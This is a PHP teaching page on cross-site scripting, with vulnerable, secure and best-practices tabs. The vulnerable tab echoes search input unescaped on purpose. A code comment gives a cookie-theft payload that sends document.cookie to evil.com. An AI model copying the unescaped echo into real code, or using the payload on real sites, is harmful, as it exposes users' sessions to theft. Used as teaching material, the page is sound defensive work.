<?php
$tab = $_GET['tab'] ?? 'vulnerable';
?>
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>XSS Demo</title>
  <style>
    body { font-family: Arial, sans-serif; max-width: 860px; margin: 30px auto; padding: 0 20px; }
    nav { margin: 10px 0 20px; }
    nav a { margin-right: 12px; }
    nav a.active { font-weight: bold; text-decoration: none; }
    h1 { border-bottom: 2px solid #333; padding-bottom: 6px; }
    .alert-danger  { background: #fdd; border: 1px solid red;   padding: 10px; margin: 10px 0; }
    .alert-success { background: #dfd; border: 1px solid green; padding: 10px; margin: 10px 0; }
    input[type=text] { width: 100%; padding: 6px; margin: 4px 0; box-sizing: border-box; }
    button { padding: 6px 18px; margin-top: 6px; }
    pre { background: #f4f4f4; border: 1px solid #ccc; padding: 12px; overflow-x: auto; }
    .output { background: #f9f9f9; border: 1px solid #ccc; padding: 10px; margin-top: 10px; }
    ul { padding-left: 20px; }
    li { margin: 6px 0; }
  </style>
</head>
<body>

<h1>Cross-Site Scripting (XSS)</h1>

<nav>
  <a href="?tab=vulnerable" <?= $tab==='vulnerable' ? 'class="active"' : '' ?>>Vulnerable</a>
  <a href="?tab=secure"     <?= $tab==='secure'     ? 'class="active"' : '' ?>>Secure</a>
  <a href="?tab=practices"  <?= $tab==='practices'  ? 'class="active"' : '' ?>>Best Practices</a>
</nav>

<?php if ($tab === 'vulnerable'): ?>

  <div class="alert-danger">
    <strong>WARNING:</strong> This page is intentionally vulnerable. 
  </div>

  <h2>Vulnerable Search Form</h2>
  <p>Try entering: <code>&lt;script&gt;alert('XSS!')&lt;/script&gt;</code></p>

  <form method="GET">
    <input type="hidden" name="tab" value="vulnerable">
    <input type="text" name="query" placeholder="Search..." value="<?= isset($_GET['query']) ? $_GET['query'] : '' ?>">
    <button type="submit">Search</button>
  </form>

  <?php if (isset($_GET['query'])): ?>
    <div class="output">
      <strong>Results for:</strong>
      <!-- VULNERABLE: raw echo, no escaping -->
      <p><?= $_GET['query'] ?></p>
    </div>
  <?php endif; ?>

  <h3>Vulnerable Code</h3>
  <pre>// BAD: user input echoed directly into HTML
echo "You searched for: " . $_GET['query'];

// Attacker payload: &lt;script&gt;alert('XSS')&lt;/script&gt;
// Cookie theft: &lt;script&gt;document.location='http://evil.com/?c='+document.cookie&lt;/script&gt;</pre>

<?php elseif ($tab === 'secure'): ?>

  <div class="alert-success">
    <strong>SECURE:</strong> Input is escaped with htmlspecialchars() before output.
  </div>

  <h2>Secure Search Form</h2>
  <p>Try the same XSS payload — it will be shown as plain text.</p>

  <?php $safe = htmlspecialchars($_GET['query'] ?? '', ENT_QUOTES, 'UTF-8'); ?>

  <form method="GET">
    <input type="hidden" name="tab" value="secure">
    <input type="text" name="query" placeholder="Search..." value="<?= $safe ?>">
    <button type="submit">Search</button>
  </form>

  <?php if (isset($_GET['query'])): ?>
    <div class="output">
      <strong>Results for (safely escaped):</strong>
      <!-- SECURE: htmlspecialchars applied -->
      <p><?= $safe ?></p>
    </div>
  <?php endif; ?>

  <h3>Secure Code</h3>
  <pre>// GOOD: escape all output with htmlspecialchars()
$safe = htmlspecialchars($_GET['query'], ENT_QUOTES, 'UTF-8');
echo "You searched for: " . $safe;

// Also set a Content-Security-Policy header:
header("Content-Security-Policy: default-src 'self'; script-src 'self'");

// Mark cookies as HttpOnly so JS cannot read them:
ini_set('session.cookie_httponly', 1);
session_start();</pre>

<?php elseif ($tab === 'practices'): ?>

  <h2>XSS Best Practices</h2>
  <ul>
    <li><strong>Output Encoding</strong> — Always use <code>htmlspecialchars($val, ENT_QUOTES, 'UTF-8')</code> before echoing user data.</li>
    <li><strong>Content-Security-Policy</strong> — Set the CSP header to whitelist trusted script sources.</li>
    <li><strong>HttpOnly Cookies</strong> — Prevents JavaScript from reading session cookies even if XSS occurs.</li>
    <li><strong>Secure Cookie Flag</strong> — Cookies sent over HTTPS only.</li>
    <li><strong>Input Validation</strong> — Reject inputs with unexpected characters on the server side.</li>
    <li><strong>Avoid innerHTML</strong> — Prefer <code>textContent</code> in JavaScript.</li>
  </ul>

  <h3>Code Example</h3>
  <pre>// Shorthand escape function
function e($value) {
    return htmlspecialchars($value, ENT_QUOTES, 'UTF-8');
}

echo "Hello, " . e($_GET['name']);

// Secure session + CSP header
ini_set('session.cookie_httponly', 1);
ini_set('session.cookie_secure',   1);
ini_set('session.cookie_samesite', 'Strict');
session_start();
header("Content-Security-Policy: default-src 'self'; script-src 'self'");</pre>

<?php endif; ?>

</body>
</html>
